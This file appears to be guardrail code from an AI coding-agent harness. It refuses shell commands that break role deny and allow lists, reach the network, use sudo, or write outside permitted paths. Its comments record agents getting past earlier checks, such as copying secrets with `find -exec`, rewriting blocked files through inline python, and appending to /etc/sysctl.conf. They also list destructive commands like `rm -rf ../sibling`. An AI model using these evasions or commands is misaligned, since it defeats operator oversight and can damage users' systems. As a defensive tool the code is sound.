        // so neither the model nor the operator is left guessing why `rm -fr`
        // tripped a rule that says `rm -rf`.
        let what: string;
        if (hit !== undefined) {
          what = `"${hit.trim().slice(0, 80)}"`;
        } else {
          const written = describeInvocation(form!.inv);
          what =
            `"${written.slice(0, 80)}"` +
            (form!.inv.via ? ` (run by ${form!.inv.via})` : "") +
            (form!.spelling !== written ? `, read as "${form!.spelling.slice(0, 80)}",` : "");
        }
        return {
          rule: "bash_deny",
          pattern,
          code: TOOL_DENIED,
          content:
            `Refused: ${what} matches a bash_deny pattern ` +
            `for this role (/${pattern}/).\n\n` +
            `This is a fixed guardrail, not a judgement about the command. ` +
            `Do not try to change it — .gnomon/ is not yours to edit. Reach ` +
            `the goal by a different operation if there is one, not by a ` +
            `different spelling of this one: an equivalent command is the same ` +
            `operation and is refused for the same reason. Otherwise say ` +
            `plainly that it cannot be done under this role.`,
          summary: `bash — denied by bash_deny (/${pattern}/)`,
        };
      }
    }
    // What was not read was not checked. Nesting this deep, or this many
    // commands in one call, is not something a coding task writes, and a
    // deny-list must not wave through the part it never saw.
    if (read.truncated) {
      return {
        rule: "bash_deny",
        code: TOOL_DENIED,
        content:
          "Refused: this command nests deeper, or runs more commands, than " +
          "gnomon reads before applying this role's bash_deny list, so part " +
          "of it would run unchecked. Split it into smaller commands.",
        summary: "bash — denied by bash_deny (command too deep to read)",
      };
    }
  }

  // A role may narrow bash to specific commands. Without this, `tools` alone
  // cannot make a role read-only: bash writes.
  if (allow && allow.length > 0) {
    const allowed = allow;
    const listed = allowed.map((p) => `/${p}/`).join(", ");
    const refuse = (why: string) => ({
      rule: "bash_allow" as const,
      code: TOOL_DENIED,
      content: `Refused: ${why}\nThis role may only run commands matching ${listed}.`,
      summary: `bash — not permitted for this role`,
    });

    const scan = scanShellCommand(command);

    // Command substitution runs a command the allow-list never sees.
    if (scan.substitution) {
      return refuse(
        "the command uses substitution ($(…), backticks, or <(…)), which runs " +
          "something this list cannot inspect."
      );
    }
    // A permitted command that redirects is still a write.
    if (scan.redirection) {
      return refuse(
        "the command redirects output (>), which writes regardless of what it runs."
      );
    }

    // Every segment on its own merits. Testing the whole string let
    // `ls /tmp; echo pwned > f` through on the strength of its first two words.
    const matches = (segment: string) =>
      allowed.some((pattern) => {
        try {
          return new RegExp(pattern).test(segment);
        } catch {
          // A pattern that will not compile must not widen the allow-list.
          return false;
        }
      });

    const offending = scan.segments.find((seg) => !matches(seg));
    if (offending !== undefined || scan.segments.length === 0) {
      return refuse(
        `"${(offending ?? command).trim().slice(0, 80)}" is not on it.`
      );
    }

    // And every program those segments run in turn. An allow-list of program
    // NAMES admitted whatever a listed program was handed: measured on v0.3.1
    // (G2b, 2026-11-01), a role allowed `^(ls|cat|grep|rg|find)\s` copied a
    // secret with `find . -name secret.txt -exec cp {} secret_backup.txt \;`.
    // A program `find -exec`, `xargs`, `env`, `sudo`, `nice`, `timeout`,
    // `sh -c`, `eval` or `echo … | sh` runs must be on the list itself, as
    // written -- `/tmp/x/grep` is not `grep`.
    //
    // This only ever adds a requirement: the segment around it already had to
    // match. Equivalent spellings (`synthetic`) are deny-only: a role allowed
    // `mv` must not be refused because the `rm` it is equivalent to is not
    // listed.
    if (read) {
      if (read.truncated) {
        return refuse(
          "it nests deeper, or runs more commands, than gnomon reads, so part of it would run unchecked."
        );
      }
      const inner = read.invocations.find(
        (inv) => inv.via !== null && !inv.synthetic && !matches(joinWords(inv.argv))
      );
      if (inner) {
        return refuse(
          `"${joinWords(inner.argv).slice(0, 80)}", which ${inner.via} runs, is not on it.`
        );
      }
    }
  }

  return null;
}

/**
 * Everything bashTool refuses before it would ask anyone or run anything: a
 * malformed call, bash_deny / bash_allow, sudo on the host. Null when none of
 * them applies.
 *
 * Extracted so `gnomon guard` decides another harness's shell call with the
 * code this loop runs, not a copy of it: bashTool calls this first and returns
 * what it returns. An outcome with no `rule` is not a refusal -- the empty
 * command fails, nothing refuses it.
 */
/**
 * The end of the bash network refusal under `[sandbox] network = false`:
 * what is refused and why, and who can change it. Factual by design since
 * v0.4.6 (CONTRACTS §39); before, it said "Do not look for another route to
 * the network -- the policy is that this session has none. If the task needs
 * it, say so plainly: ...", a stop cue that also misdescribed what the
 * filter enforces.
 */
export const NETWORK_REFUSAL_TAIL =
  `Under that setting gnomon refuses a command line that is itself a network call: ` +
  `a network client such as curl, wget, nc or ssh, scp or rsync to a remote host, ` +
  `inline interpreter code that opens a connection, or /dev/tcp. ` +
  `The operator can grant network access with /network on, or network = true in policy.toml.`;

export function bashPrecheck(args: Record<string, unknown>, ctx: ToolContext): Precheck | null {
  // String({}) is "[object Object]", which the shell dutifully tried to run
  // and reported as exit 127. A malformed call should be refused, not executed.
  // Only a NON-STRING is refused. An empty string is harmless -- the shell runs
  // nothing and exits 0 -- and a turn that recovers from one must not be stamped
  // a refusal, which is a contract this suite already pins.
  if (typeof args.command !== "string") {
    return {
      rule: "malformed",
      code: TOOL_DENIED,
      content:
        `Refused: bash needs a \`command\` string, and got ${
          Array.isArray(args.command) ? "an array" : typeof args.command
        }. String({}) is "[object Object]", which the shell would try to run.`,
      summary: `bash — command is not a string`,
    };
  }
  const command = args.command;
  if (!command.trim()) {
    return { code: TOOL_FAILED, content: "Empty command.", summary: "bash — empty" };
  }

  if (ctx.writeAllowRun !== undefined) {
    if (args.interactive === true || args.background === true) return scopedRefusal("bash", "Interactive or background execution is not scoped.");
    const r = scopedShellRefusal(command, ctx);
    if (r) return r;
  }

  // Deny first, then the allow-list: see bashPolicy.
  const refused = bashPolicy(command, ctx.bashAllow, ctx.bashDeny);
  if (refused && applies(ctx, "bash", refused)) return refused;

  // outside_root is held back to the end: a more specific rule on the same
  // command (a secret it names, the network it reaches) names it instead.
  const deferred: Precheck[] = [];
  const outside = bashWriteRefusal(command, ctx, deferred);
  if (outside) return outside;

  // `[sandbox] network = false` used to stop webfetch and nothing else, and
  // the startup note said so: G2b (2026-11-01) reached its canary from a
  // network = false surface with curl and with python. A surface that says
  // "no network" now also refuses the commands whose purpose is the network.
  //
  // An intent filter over the command's words, and the startup note, /network
  // and the README say so: a script, a package manager or a build tool
  // reaches the network without naming curl, and that is not refused. The
  // message to the model states what was refused and why, and nothing else.
  // Until v0.4.6 it also said "Do not look for another route to the
  // network": a stop cue that misdescribed the enforcement (`pip download`
  // passes this filter) and ended work on tasks whose container had network
  // (research note 07: 4-6 such refusals per arm; R2's vpp curl at 45 s).
  // With exec = "docker" the container
  // also gets --network none, which is isolation; this check runs there too,
  // so the same command gets the same answer on either side of that switch.
  const scopedDockerNetwork = ctx.writeAllowRun !== undefined && ctx.exec?.mode === "docker";
  if (ctx.network === false || scopedDockerNetwork) {
    // `[sandbox] allow_package_index` (sweep_knobs.ts): a package download
    // from a listed host is not refused. Empty, the default, is the filter as
    // it was: the same call, the same answer. Inert under exec = "docker",
    // whose --network none no host list opens, and under exec = "os", whose
    // supervisor admits loopback only (packageIndexOf).
    const listed = packageIndexOf(ctx);
    const egress = bashNetworkEgress(command, listed);
    const refusal: Precheck | null = egress && {
        // The rule was missing, and toolCallPolicy reads a precheck with no rule
        // as "the call would fail on its own": `gnomon guard` allowed curl under
        // network = false unless a bash_deny pattern also named it.
        rule: "network",
        code: TOOL_DENIED,
        content:
          `Refused: "${egress.command.slice(0, 80)}" reaches the network (${egress.why}), ` +
          (scopedDockerNetwork ? "and scoped Docker commands run with network disabled.\n\n" :
            "and .gnomon/policy.toml sets [sandbox] network = false.\n\n") +
          (listed.length > 0
            ? `The only exception is a package download from ${listed.join(", ")} ` +
              `([sandbox] allow_package_index): pip, uv or npm install or download, or a plain curl or wget GET, ` +
              `naming only those hosts.\n\n`
            : "") +
          NETWORK_REFUSAL_TAIL,
        summary: "bash — refused (network = false)",
      };
    if (refusal && applies(ctx, "bash", refusal)) return refusal;
  }

  // Privilege escalation on the host is refused outright, before any approval
  // prompt. Session-wide approval ("s") covers every gated call, and stdin is
  // closed, so the only sudo that can succeed here is one that needs no
  // password -- exactly the one nobody meant to grant. Observed 2026-09-29: a
  // session-approved agent ran `echo ... | sudo tee -a /etc/sysctl.conf`.
  // Inside the docker sandbox it is the container's root, not the host's.
  if (ctx.exec?.mode !== "docker" && SUDO_AT_COMMAND_POSITION.test(command)) {
    const refusal: Precheck = {
      rule: "sudo",
      code: TOOL_DENIED,
      content:
        "Refused: gnomon does not run sudo. Changing the machine outside this " +
        "repository is the operator's call. Stop and give them the exact command " +
        "to run themselves, and say why it is needed.",
      summary: "bash — refused (sudo)",
    };
    if (applies(ctx, "bash", refusal)) return refusal;
  }
  // gnomon's own records (`rules` family, floor `prevent`): a shell command
  // reading or archiving a record directory or file (cat, grep, head, tar,
  // input redirects, globs). Always active, even without `[governance]`.
  // Then the `secrets` family (only where governance is declared).
  return recordWordRefusal(command, ctx) ?? secretWordRefusal(command, ctx) ?? deferred[0] ?? null;
}

/**
 * write_allow, applied to the files a shell command names as its output.
 *
 * write_allow bounded `write` and `edit` only, so it bounded nothing a model
 * refused there could not do in bash. G1c (2026-11-01, opencode V2 under
 * `gnomon guard`, role write_allow = src/**, tests/**): refused an edit of
 * CHANGELOG.md, two trials rewrote it with `python3 - <<PY …
 * Path("CHANGELOG.md").write_text(…)`; refused `rm -rf var/`, one deleted the
 * ignored database with `rm var/local.db && rmdir var`. Each of those names
 * its target, and each is now put to the same list `write` is.
 *
 * What is judged (shellWriteTargets, shell.ts): redirections; the operands of
 * rm, rmdir, unlink, shred, truncate, touch, mkdir, tee, cp, mv, install, ln,
 * dd of=, curl -o, wget -O, sed -i and perl -i; and literal paths that inline
 * python, node, perl or ruby code hands to a call that writes, directly or
 * through one name bound to the literal (`p = Path("x")` ... `p.write_text`),
 * in `-c`/`-e` code or a here-document fed to the interpreter.
 *
 * Beside write_allow, the same targets are put, for EVERY role, to the rules
 * that guard what the agent must never rewrite (INJ-2026-11):
 *  - `record`: gnomon's records, including a recursive removal of a directory
 *    above them (`rm -rf ../repo`, `find . -delete`, `shutil.rmtree(".")`) and
 *    a `git clean` / `git stash -u` that would remove them;
 *  - `surface`: `.gnomon/` itself -- a shell write there is refused like the
 *    record rule refuses one into the trail; the write tool under /allow is
 *    the only consented route;
 *  - `git_hooks`: `.git/hooks/` and `.git/config`, which git runs or reads on
 *    the operator's next commit, outside any call gnomon decides.
 *
 * What is not, said rather than guessed:
 *  - a path outside the repository root. write_allow is about what the
 *    repository may become; scratch files in /tmp are not its business, and
 *    the file tools' sandbox does not bind bash.
 *  - a path that starts with a variable the line does not assign. A glob or a
 *    variable later in the path is judged by the literal part before it
 *    (`var/*` is under `var/`).
 *  - a path code builds at run time, and anything a script FILE does. Like
 *    bash_deny this reads intent, not effects; `[sandbox] exec = "os"` or
 *    `"docker"` is containment.
 *
 * Where the shell IS when it writes is read through `cd`, `pushd` and `popd`
 * in subshells, groups and nested shells (shell.ts, CwdTracker). A relative
 * target after a `cd` gnomon cannot follow (`cd "$X"`) is refused under
 * write_allow rather than waved through: a rule that bounds where a role
 * writes cannot pass a write it cannot place.
 */
function bashWriteRefusal(command: string, ctx: ToolContext, deferred: Precheck[] = []): Precheck | null {
  const allowed = ctx.writeAllow?.filter((p) => p.trim().length > 0) ?? [];
  const root = resolve(ctx.root);
  const home = homedir();
  /** A directory the tracker names: relative to the root, absolute, or under ~. */
  const dirAbs = (d: string): string => (d === "~" || d.startsWith("~/") ? join(home, d.slice(1)) : resolve(root, d));
  const opts = {
    dirExists: (d: string) => {
      try {
        return statSync(dirAbs(d)).isDirectory();
      } catch {
        return false;
      }
    },
  };
  const resolveTarget = (written: string, cwd: string | null): string | null => {
    // `$HOME/…` and `${HOME}/…` name the home directory as surely as `~/…`
    // does, and the user-level hook settings live there (GBS-LAYER pilot:
    // `printf … > $HOME/.claude/settings.json`).
    const path = written.replace(/^(\$HOME|\$\{HOME\})(?=\/|$)/, "~");
    const cut = path.search(/[$`*?[{]/);
    if (cut === 0) return null;
    const literal = cut < 0 ? path : `${path.slice(0, cut)}x`;
    if (literal === "~" || literal.startsWith("~/")) return join(home, literal.slice(1));
    if (literal.startsWith("~")) return null;
    if (isAbsolute(literal)) return resolve(literal);
    if (cwd === null) return null;
    return resolve(dirAbs(cwd), literal);
  };
  const recordHit = (path: string, how: string, abs?: string): Precheck => ({
    ...recordRefusal("bash", path),
    content:
      abs !== undefined && inGnomonState(abs)
        ? `Refused: this command writes "${path}" (${how}), inside gnomon's own state on this machine ` +
          `(${gnomonDataDir().split(sep).join("/")}: the trust store, stored keys, exec floors). ` +
          `What this machine trusts is the person's to decide, with \`gnomon trust\` and ` +
          `\`gnomon key\`; no role changes it, whatever the approval gate says.`
        : `Refused: this command writes "${path}" (${how}), inside gnomon's own records ` +
          `(${recordDirs(ctx).map((d) => relative(root, d).split(sep).join("/") || d).join(", ")}).\n\n` +
          RECORD_WHY,
  });
  const surfaceHit = (path: string, how: string): Precheck => ({
    rule: "surface",
    code: TOOL_DENIED,
    content:
      `Refused: this command writes "${path}" (${how}), inside .gnomon/, the surface that ` +
      `decides how this agent behaves. No role changes it through the shell: a surface ` +
      `change is a person's act -- proposed with the skill tool and accepted, or written ` +
      `with the write tool once the person allows it (/allow custom|all) -- so that it ` +
      `moves the surface hash where someone sees it.`,
    summary: `bash ${path} — refused (surface is read-only)`,
  });
  const hooksHit = (path: string, how: string): Precheck => gitHooksRefusal("bash", path, how);
  const hostHit = (path: string, how: string): Precheck => hostHooksRefusal("bash", path, how);
  // The levelled families (ci, secrets): refused only where their level
  // applies; below it the verdict is recorded and the next target judged.
  const levelledHit = (rule: "ci_path" | "secret_path", path: string, how: string): Precheck | null => {
    const r = rule === "ci_path" ? ciRefusal("bash", path, how) : secretRefusal("bash", path, `${how}, which writes it`);
    return applies(ctx, "bash", r) ? r : null;
  };

  // chmod / chown / chgrp only where outside_root can judge them: no other
  // rule ever judged a mode change, and none starts to here.
  const modes = ctx.protectedPaths !== undefined && ctx.sandbox !== "off";
  const all = shellWriteTargets(command, { ...opts, modes }).targets;
  const targets = all.filter((t) => !MODE_CHANGERS.has(t.how));
  const modeChanges = all.filter((t) => MODE_CHANGERS.has(t.how));
  const protectedDirs = (): Array<{ dir: string; kind: "record" | "surface" }> => [
    ...recordDirs(ctx).map((dir) => ({ dir, kind: "record" as const })),
    { dir: surfaceDir(ctx), kind: "surface" as const },
  ];

  // What each target means. Most are written; some are not written but name
  // what is (a patch's paths, an archive's members); a link's source is not
  // written but must not be a record.
  type Judged = { path: string; abs: string; how: string; writeAllow: boolean; t: WriteTarget };
  const judged: Judged[] = [];
  for (const t of targets) {
    // A glob that could name a record or the surface (`.gnomon-aud*/a.jsonl`,
    // `.[!.]*`): the literal part before the first wildcard is a prefix of
    // one. A wildcard at the start of a name says nothing; `*` does not
    // match a dot-directory anyway.
    const star = t.path.search(/[*?[{]/);
    if (star > 0 && t.cwd !== null && !t.path.slice(0, star).includes("$")) {
      const literal = t.path.slice(0, star);
      const slash = literal.lastIndexOf("/");
      const base = resolve(dirAbs(t.cwd), slash >= 0 ? literal.slice(0, slash + 1) : "");
      const name = recordPathKey(slash >= 0 ? literal.slice(slash + 1) : literal);
      const under = protectedPath(ctx, base, ["record", "surface", "host_hooks", "ci_path", "secret_path"]);
      if (under?.rule === "record") return recordHit(t.path, t.how);
      if (under?.rule === "surface") return surfaceHit(t.path, t.how);
      if (under?.rule === "host_hooks") return hostHit(t.path, t.how);
      if (under?.rule === "ci_path" || under?.rule === "secret_path") {
        const r = levelledHit(under.rule, t.path, t.how);
        if (r) return r;
      }
      for (const p of protectedDirs()) {
        if (name !== "" && recordPathKey(dirname(p.dir)) === recordPathKey(base) && recordPathKey(basename(p.dir)).startsWith(name)) {
          return p.kind === "record" ? recordHit(t.path, t.how) : surfaceHit(t.path, t.how);
        }
      }
      // `.clau*/settings.json`, `.claude/sett*`: a prefix of a hook file's
      // name, or of a directory on the way to one.
      for (const h of hostHookPaths(ctx.root)) {
        for (let d = h; dirname(d) !== d; d = dirname(d)) {
          if (recordPathKey(dirname(d)) === recordPathKey(base)) {
            if (name !== "" && recordPathKey(basename(d)).startsWith(name)) return hostHit(t.path, t.how);
            break;
          }
        }
      }
    }
    const abs = resolveTarget(t.path, t.cwd);
    if (!abs) {
      // A glob at the start of the name (`cd ../sibling && rm -f *`) lands in
      // the directory the shell is in, when that is known.
      if (deferred.length === 0 && t.cwd !== null && /^[*?[{]/.test(t.path) && t.how !== "ln (source)") {
        const r = outsideRootRefusal(ctx, t.path, join(dirAbs(t.cwd), "x"), t.how, t.recursive === true);
        if (r && applies(ctx, "bash", r)) deferred.push(r);
      }
      // Where the shell is, is not known (`cd "$X"`), and the path is a
      // literal relative one. A name that IS a protected directory is
      // refused wherever it lands; under write_allow, so is the rest.
      if (t.cwd === null && t.path.search(/[$`]/) !== 0 && !t.path.startsWith("~")) {
        const names = t.path.split("/").map((c) => recordPathKey(c));
        for (const p of protectedDirs()) {
          if (names.includes(recordPathKey(basename(p.dir)))) {
            return p.kind === "record" ? recordHit(t.path, t.how) : surfaceHit(t.path, t.how);
          }
        }
        if (/^\.git(\/|$)|\/\.git\//.test(t.path) && /(^|\/)\.git\/(hooks|config)(\/|$)/.test(t.path)) return hooksHit(t.path, t.how);
        if (HOST_HOOK_REL.test(t.path.replace(/\/+$/, ""))) return hostHit(t.path, t.how);
        // A recursive removal of a directory that holds one (`rm -rf .claude`).
        if (t.recursive && /(^|\/)(\.claude|\.opencode|\.cursor)\/?$/.test(t.path)) return hostHit(t.path, t.how);
        // A git clean, or a recursive removal of `.` or `..`, from a directory
        // gnomon cannot place may be the one above the records.
        const upward = t.recursive === true && /^(\.\.?\/?)+$/.test(t.path);
        const reached = (p: { dir: string }) =>
          existsSync(p.dir) && (t.clean !== undefined || removalMatches(p.dir, root, t.path, t.names));
        if ((t.clean || upward) && protectedDirs().some(reached)) {
          return recordHit(t.path, `${t.how}, from a directory gnomon cannot place`);
        }
        if (allowed.length > 0 && t.how !== "ln (source)" && t.how !== "find -delete" && !t.clean) {
          const refusal: Precheck = {
            rule: "write_allow",
            code: TOOL_DENIED,
            content:
              `Refused: this command writes "${t.path}" (${t.how}) after a \`cd\` gnomon cannot ` +
              `follow, so where it lands is not known, and this role may write only ` +
              `${allowed.map((p) => `"${p}"`).join(", ")}.\n\n` +
              `write_allow refuses a write it cannot place. Write the path from the repository ` +
              `root, or cd to a literal directory first.`,
            summary: `bash — writes ${t.path}, not permitted for this role`,
          };
          if (applies(ctx, "bash", refusal)) return refusal;
        }
      }
      continue;
    }
    if (t.how === "git apply (patch)") {
      for (const p of patchPaths(abs)) {
        const at = resolve(dirAbs(t.cwd ?? ""), p);
        judged.push({ path: p, abs: at, how: "git apply", writeAllow: true, t });
      }
      continue;
    }
    if (t.how === "tar -x (archive)" || t.how === "unzip (archive)") {
      const into = targets.find((x) => x.how === t.how.replace("(archive)", "(into)") && x.cwd === t.cwd);
      const base = (into && resolveTarget(into.path, into.cwd)) ?? resolve(dirAbs(t.cwd ?? ""));
      for (const m of archiveMembers(abs, t.how.startsWith("tar") ? "tar" : "unzip", fsRoots(ctx))) {
        judged.push({ path: m, abs: resolve(base, m), how: t.how.replace(" (archive)", ""), writeAllow: true, t });
      }
      continue;
    }
    // An extraction's own directory is judged by write_allow only when the
    // command names it; "." (where the shell is) says nothing about members.
    // A `find -delete` starting at `.` or at an ancestor of an allowed path
    // (for example `find . -name '*.pyc' -delete`, INJ-2026-11) names where it
    // starts rather than what it deletes, so write_allow exempts it; however,
    // a `find <subdir> ... -delete` targeting a specific non-root directory
    // strictly disjoint from every write_allow pattern can only delete outside
    // write_allow and is judged against write_allow.
    const findDisjointSubdir = (() => {
      if (t.how !== "find -delete" || allowed.length === 0) return false;
      const relDir = relative(root, abs).split(sep).join("/").replace(/\/+$/, "");
      if (!relDir || relDir === "." || escapesBase(relDir)) return false;
      if (writeAllowed(ctx, join(abs, "__gnomon_find_probe__")).ok) return false;
      const dirPrefix = `${relDir}/`;
      const couldReachAllowed = allowed.some((pat) => {
        const clean = pat.trim().replace(/^\.\//, "");
        if (clean.startsWith("**")) return true;
        const wild = clean.search(/[*?[{]/);
        const lit = wild < 0 ? clean : clean.slice(0, wild);
        if (!lit) return clean.includes("**") || clean.includes("/");
        return lit.startsWith(dirPrefix) || lit === relDir;
      });
      return !couldReachAllowed;
    })();
    const reach = (t.how === "find -delete" && !findDisjointSubdir) || t.how === "git rm --cached" || t.clean !== undefined;
    const writeAllow = !reach && t.how !== "ln (source)" && !((t.how === "tar -x (into)" || t.how === "unzip (into)") && t.path === ".");
    judged.push({ path: t.path, abs, how: t.how, writeAllow, t });
  }

  for (const j of judged) {
    // gnomon's own records bind every role, with or without write_allow, and
    // are judged before the in-repository test: a custom [audit] dir may sit
    // outside the root. A second name for a record -- a hard link made
    // earlier -- is the record.
    const guarded = protectedPath(ctx, j.abs);
    if (guarded?.rule === "record") return recordHit(j.path, j.how, j.abs);
    // A removal of a directory ABOVE the records (or the surface) removes
    // them too: `rm -rf ../repo`, `find . -name '*.jsonl' -delete`.
    if (j.t.clean) {
      const hit = cleanReaches(ctx, j.abs, j.t.clean);
      if (hit?.kind === "record") {
        const r = recordHit(j.path, `${j.how}, which removes ${hit.what}`);
        if (j.how !== "git clean") return r;
        const keep = recordDirs(ctx).map((d) => `-e ${relative(root, d).split(sep).join("/") || d}`).join(" ");
        return { ...r, content: `${r.content}\n\nTo clean everything else, keep them out of it: git clean … ${keep}` };
      }
      if (hit?.kind === "host_hooks") return hostHit(j.path, `${j.how}, which removes ${hit.what}`);
      if (hit) return surfaceHit(j.path, `${j.how}, which removes ${hit.what}`);
    } else if (j.t.recursive) {
      for (const p of protectedDirs()) {
        if (isAncestor(j.abs, p.dir) && removalMatches(p.dir, j.abs, j.path, j.t.names)) {
          return p.kind === "record"
            ? recordHit(j.path, `${j.how}, which removes everything below it`)
            : surfaceHit(j.path, `${j.how}, which removes everything below it`);
        }
      }
      // `rm -rf ~/.local/share`: gnomon's state goes with what holds it.
      {
        const state = gnomonDataDir();
        if (existsSync(state) && isAncestor(j.abs, state) && removalMatches(state, j.abs, j.path, j.t.names)) {
          return recordHit(j.path, `${j.how}, which removes everything below it`, state);
        }
      }
      // `rm -rf .claude`, `mv .opencode x`: the hook configuration goes with
      // the directory that holds it.
      for (const h of hostHooksBelow(ctx, j.abs)) {
        if (removalMatches(h, j.abs, j.path, j.t.names)) {
          return hostHit(j.path, `${j.how}, which removes ${relative(root, h).split(sep).join("/") || h}`);
        }
      }
      // `rm -rf .github`, `rm -rf ~`: a CI definition or a secret goes with
      // the directory that holds it.
      if (!guarded) {
        for (const rule of ["ci_path", "secret_path"] as const) {
          const below = protectedBelow(ctx, j.abs, rule);
          if (below && removalMatches(below, j.abs, j.path, j.t.names)) {
            const r = levelledHit(rule, j.path, `${j.how}, which removes ${relative(root, below).split(sep).join("/") || below}`);
            if (r) return r;
          }
        }
      }
    }
    if (guarded?.rule === "surface") return surfaceHit(j.path, j.how);
    if (guarded?.rule === "git_hooks") return hooksHit(j.path, j.how);
    if (guarded?.rule === "host_hooks") return hostHit(j.path, j.how);
    if (guarded?.rule === "ci_path" || guarded?.rule === "secret_path") {
      const r = levelledHit(guarded.rule, j.path, j.how);
      if (r) return r;
    }
    // Outside the root: the bash half of the file tools' sandbox, only under
    // a declared governance. A link's source is not written. Held for the
    // caller (bashPrecheck), which lets a more specific rule name it first.
    if (deferred.length === 0 && j.how !== "ln (source)") {
      const r = outsideRootRefusal(ctx, j.path, j.abs, j.how, j.t.recursive === true);
      if (r && applies(ctx, "bash", r)) deferred.push(r);
    }
    if (!j.writeAllow) continue;
    const rel = relative(root, j.abs);
    if (escapesBase(rel)) continue;
    if (allowed.length === 0) continue;
    const scope = writeAllowed(ctx, j.abs);
    if (scope.ok) continue;
    const refusal: Precheck = {
      rule: "write_allow",
      code: TOOL_DENIED,
      content:
        `Refused: this command writes "${scope.rel}" (${j.how}), and this role may write ` +
        `${scope.listed}.\n\n` +
        `write_allow binds the shell as well as write and edit. Do not reach the same ` +
        `file another way: a different command writing it is the same change and is ` +
        `refused for the same reason. If the task needs it, say so plainly.`,
      summary: `bash — writes ${scope.rel}, not permitted for this role`,
    };
    if (applies(ctx, "bash", refusal)) return refusal;
  }
  for (const t of modeChanges) {
    const abs = deferred.length === 0 ? resolveTarget(t.path, t.cwd) : null;
    if (!abs) continue;
    const r = outsideRootRefusal(ctx, t.path, abs, t.how, t.recursive === true);
    if (r && applies(ctx, "bash", r)) deferred.push(r);
  }

  const committed = surfaceCommitRefusal(command, ctx);
  if (committed) return committed;

  // `git config core.hooksPath …` and the other keys git runs: a persistent
  // way to run code on the operator's next git command, which names no file.
  const exec = gitExecConfigs(command)[0];
  if (exec) {
    return gitHooksRefusal("bash", exec.key, `git config ${exec.key}`);
  }
  return null;
}

/** What a removal removes is the name, not what a symlink at that name points to. */
const REMOVES_THE_NAME = new Set(["rm", "unlink", "rmdir", "mv (source)", "find -delete"]);

/**
 * How the operator grants a second root, in the words a refused call carries
 * to the model and to the user. One text for every refusal that is "this
 * reaches outside the project root" (the file tools' `sandbox` rule and the
 * shell's `outside_root`), so the way out is never left for the model to guess.
 *
 * What gnomon supports today: `[sandbox] extra_roots` in .gnomon/policy.toml
 * (a relative path to another checkout; read, write, edit and shell writes all
 * honour it; the session pins its sandbox at start, so a grant added mid-run
 * takes effect after the operator restarts gnomon) and the operator's own
 * `/sandbox off` for this session only. The agent edits neither.
 */
export function outsideRootGrantHint(): string {
  return (
    `To work in a second repository the operator grants it: add [sandbox] extra_roots = ["../other-repo"] ` +
    `to .gnomon/policy.toml (a relative path, hashed with the surface so the grant shows in the trail) and ` +
    `restart gnomon, or type /sandbox off to lift the boundary for this session only. Do not edit ` +
    `policy.toml yourself -- a running session cannot loosen its own sandbox. Without a grant the safest ` +
    `route is to run gnomon from the other repository, or to leave the change as a patch or file inside ` +
    `this project for the operator to apply there.`
  );
}

/**
 * `outside_root` (shared-governance; CONTRACTS.md §38): does a shell write or
 * removal land outside every place this session may change?
 *
 * The file tools have refused a path outside the root since the sandbox
 * existed (`sandbox`, family write); a shell command naming the same path was
 * not judged at all (GBS-LAYER pilot G-4, 2026-11-06: `rm -rf ../sibling`,
 * `echo … >> ~/.bashrc`, `cp … ../sibling/` all ran). This puts the targets
 * shellWriteTargets reads -- redirections, rm/mv/cp/tee/dd/install/ln/
 * truncate/sed -i/… operands, `find -delete`, literal paths in inline
 * python/node code, through `cd` sequences gnomon can follow -- to the same
 * boundary. Reads are not judged.
 *
 * Answers only where governance is declared (ctx.protectedPaths, the same
 * opt-in as secret_path and ci_path), so an undeclared surface decides every
 * command exactly as before, and not under `[sandbox] level = "off"`, which
 * is the operator saying the root does not bound the agent.
 *
 * Not outside: the root and every `[sandbox] extra_roots` (real paths, so a
 * symlink inside the root pointing out is out); a write_allow pattern that
 * names the place itself (`../shared/**`, `/srv/out/**`, `~/notes/**`; a
 * pattern of the repository's own, `**`, does not reach out); and scratch
 * space -- the system temp directories -- EXCEPT the directory that holds
 * this project when the project itself lives in temp space, whose other
 * entries are its neighbours (a checkout in /tmp/x/ws may write /tmp/notes,
 * never /tmp/x/sibling). A target gnomon cannot place (`cd "$X"`, a path that
 * starts with a variable other than HOME) is not claimed: containment is
 * `[sandbox] exec`.
 */
function outsideRootRefusal(ctx: ToolContext, path: string, abs: string, how: string, recursive: boolean): Precheck | null {
  if (!ctx.protectedPaths || ctx.sandbox === "off") return null;
  // Git Bash on Windows: `/tmp` is the user's temp directory, not `\\tmp` on
  // the current drive, which is where Node would resolve it.
  if (process.platform === "win32" && /^\/tmp(\/|$)/.test(path)) return null;
  // A removal of a symlink removes the link (`rm -rf vendor_link`); a write
  // through one writes where it points (`echo >> link_to_bashrc`), and so does
  // a removal spelled through it (`rm -rf link/`, `rm link/x`).
  const real =
    REMOVES_THE_NAME.has(how) && !/[/\\]$/.test(path)
      ? join(realpathOfNearest(dirname(abs)), basename(abs))
      : realpathOfNearest(abs);
  const under = (dir: string) => {
    const rel = relative(dir, real);
    return !escapesBase(rel);
  };
  const realRoot = realpathOrSelf(resolve(ctx.root));
  for (const r of [ctx.root, ...(ctx.extraRoots ?? [])]) if (under(realpathOrSelf(resolve(r)))) return null;
  if (outsideWriteAllowed(ctx, realRoot, real)) return null;
  const holder = dirname(realRoot);
  const inside = (dir: string, p: string) => {
    const rel = relative(dir, p);
    return !escapesBase(rel);
  };
  // A recursive removal reaches everything below where it starts; through a
  // glob (`rm -rf /tmp/*`), everything below the glob's directory.
  const top = /[*?[{]/.test(path) ? dirname(real) : real;
  let scratch = false;
  for (const t of scratchDirs()) {
    if (!under(t)) continue;
    // The project lives in temp space: its neighbours, and what holds it,
    // are not scratch.
    const neighbour = inside(t, holder) && (under(holder) || (recursive && inside(top, holder)));
    scratch = !neighbour;
    break;
  }
  if (scratch) return null;
  const removes = recursive || REMOVES_THE_NAME.has(how);
  return {
    rule: "outside_root",
    code: TOOL_DENIED,
    content:
      `Refused: this command ${removes ? "removes" : "writes"} "${path}" (${how}), which is ` +
      `${real.split(sep).join("/")}, outside the repository root (${realRoot.split(sep).join("/")}).\n\n` +
      `A session changes its own project. Another project, the home directory and the rest of the ` +
      `machine are not this task's to change -- the write and edit tools refuse the same paths. ` +
      `Scratch files belong in the system temp directory. Do not reach the same place another way: ` +
      `a different command writing it is the same change. If the task needs it, say so plainly. ` +
      outsideRootGrantHint(),
    summary: `bash ${path.slice(0, 80)} — refused (outside the root)`,
  };
}

/** A write_allow pattern that names a place outside the root, matching `real`. */
function outsideWriteAllowed(ctx: ToolContext, realRoot: string, real: string): boolean {
  const slash = (p: string) => p.split(sep).join("/");
  for (const pattern of ctx.writeAllow ?? []) {
